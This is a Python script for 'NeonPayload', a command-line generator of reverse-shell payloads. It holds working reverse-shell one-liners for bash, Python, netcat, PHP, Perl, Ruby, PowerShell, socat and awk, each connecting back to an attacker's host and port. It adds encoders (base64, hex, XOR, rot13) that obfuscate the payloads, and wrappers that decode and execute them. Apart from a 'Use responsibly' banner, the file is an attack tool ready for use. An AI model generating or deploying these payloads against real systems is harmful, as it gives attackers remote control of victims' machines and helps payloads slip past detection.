#!/usr/bin/env python3
"""NeonPayload - Payload Generator & Encoder v1.0
Generates reverse shells, obfuscated payloads, encoders for multiple platforms"""
import base64,os,sys,random,string,binascii,json
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m"
print(f"{C}{B}\n  ██████╗  █████╗ ██╗   ██╗██╗      ██████╗  █████╗ ██████╗\n  ██╔══██╗██╔══██╗╚██╗ ██╔╝██║     ██╔═══██╗██╔══██╗██╔══██╗\n  ██████╔╝███████║ ╚████╔╝ ██║     ██║   ██║███████║██║  ██║\n  ██╔═══╝ ██╔══██║  ╚██╔╝  ██║     ██║   ██║██╔══██║██║  ██║\n  ██║     ██║  ██║   ██║   ███████╗╚██████╔╝██║  ██║██████╔╝\n  ╚═╝     ╚═╝  ╚═╝   ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═════╝\n  NeonPayload Generator v1.0  |  Use responsibly{E}")

PAYLOADS={
"bash_tcp":     "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
"bash_udp":     "bash -i >& /dev/udp/{lhost}/{lport} 0>&1",
"python3_tcp":  "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'",
"python2_tcp":  "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
"nc_mkfifo":    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
"nc_e":         "nc -e /bin/bash {lhost} {lport}",
"php_tcp":      "php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
"perl_tcp":     "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
"ruby_tcp":     "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{lhost}\",\"{lport}\");while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}}end'",
"powershell":   "$client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()",
"socat":        "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}",
"awk_tcp":      "awk 'BEGIN {{s = \"/inet/tcp/0/{lhost}/{lport}\"; while(42) {{ do{{ printf \"shell>\" |& s; s |& getline c; if(c){{ while ((c |& getline) > 0) print |& s; close(c) }} }} while(c != \"exit\") }}}}'",
}

ENCODERS=["raw","base64","base64_double","url","hex","rot13","xor_ff"]

def encode(payload,encoder):
    pb=payload.encode()
    if encoder=="raw": return payload
    elif encoder=="base64": return base64.b64encode(pb).decode()
    elif encoder=="base64_double": return base64.b64encode(base64.b64encode(pb)).decode()
    elif encoder=="url":
        from urllib.parse import quote; return quote(payload,safe="")
    elif encoder=="hex": return binascii.hexlify(pb).decode()
    elif encoder=="rot13":
        return payload.translate(str.maketrans(
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
            "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm"))
    elif encoder=="xor_ff":
        return binascii.hexlify(bytes(b^0xff for b in pb)).decode()
    return payload

def wrap_decoder(encoded,encoder,original_lang):
    if encoder=="base64" and "python" in original_lang:
        return f"python3 -c \"import base64,os;exec(base64.b64decode('{encoded}'))\""
    elif encoder=="base64" and "bash" in original_lang:
        return f"echo {encoded}|base64 -d|bash"
    elif encoder=="hex":
        return f"echo '{encoded}'|xxd -r -p|bash"
    return encoded

def list_payloads():
    print(f"\n{Y}  {'Name':<20} Platform{E}")
    print("  "+"-"*40)
    platforms={"bash":"Linux","python":"Multi","nc":"Multi","php":"Web","perl":"Multi",
                "ruby":"Multi","powershell":"Windows","socat":"Multi","awk":"Linux"}
    for name in PAYLOADS:
        plat=next((v for k,v in platforms.items() if k in name),"Multi")
        print(f"  {C}{name:<20}{E} {plat}")

def generate(name,lhost,lport,encoder="raw"):
    if name not in PAYLOADS:
        print(f"{R}[-] Unknown payload: {name}{E}"); return
    raw=PAYLOADS[name].format(lhost=lhost,lport=lport)
    print(f"\n{C}[*] Payload: {name}{E}")
    print(f"{C}[*] Encoder: {encoder}{E}")
    print(f"{Y}[*] LHOST={lhost}  LPORT={lport}{E}\n")
    encoded=encode(raw,encoder)
    if encoder!="raw":
        wrapped=wrap_decoder(encoded,encoder,name)
        print(f"{G}[Encoded — {encoder}]{E}")
        print(f"  {wrapped}\n")
    print(f"{G}[Raw payload]{E}")
    print(f"  {raw}\n")
    # Save
    fname=f"payload_{name}_{encoder}.txt"
    with open(fname,"w") as f:
        f.write(raw+"\n")
        if encoder!="raw": f.write(f"\n# Encoded ({encoder}):\n{encoded}\n")
    print(f"{C}[*] Saved to {fname}{E}")

def interactive():
    print(f"\n{Y}Commands: list, gen <name> <lhost> <lport> [encoder], encoders, exit{E}\n")
    while True:
        try:
            cmd=input(f"{R}payload>{E} ").strip()
            if not cmd: continue
            p=cmd.split(); c=p[0]
            if c in("exit","quit"): break
            elif c=="list": list_payloads()
            elif c=="encoders": print(f"  {', '.join(ENCODERS)}")
            elif c=="gen" and len(p)>=4:
                enc=p[4] if len(p)>4 else "raw"
                generate(p[1],p[2],p[3],enc)
            else: print(f"Usage: gen <payload_name> <lhost> <lport> [encoder]")
        except(KeyboardInterrupt,EOFError): print(); break

import argparse
ap=argparse.ArgumentParser()
ap.add_argument("payload",nargs="?",help="Payload name")
ap.add_argument("-l","--lhost",default="10.0.0.1")
ap.add_argument("-p","--lport",default="4444")
ap.add_argument("-e","--encoder",default="raw")
ap.add_argument("--list",action="store_true")
args=ap.parse_args()
if args.list: list_payloads()
elif args.payload: generate(args.payload,args.lhost,args.lport,args.encoder)
else: interactive()
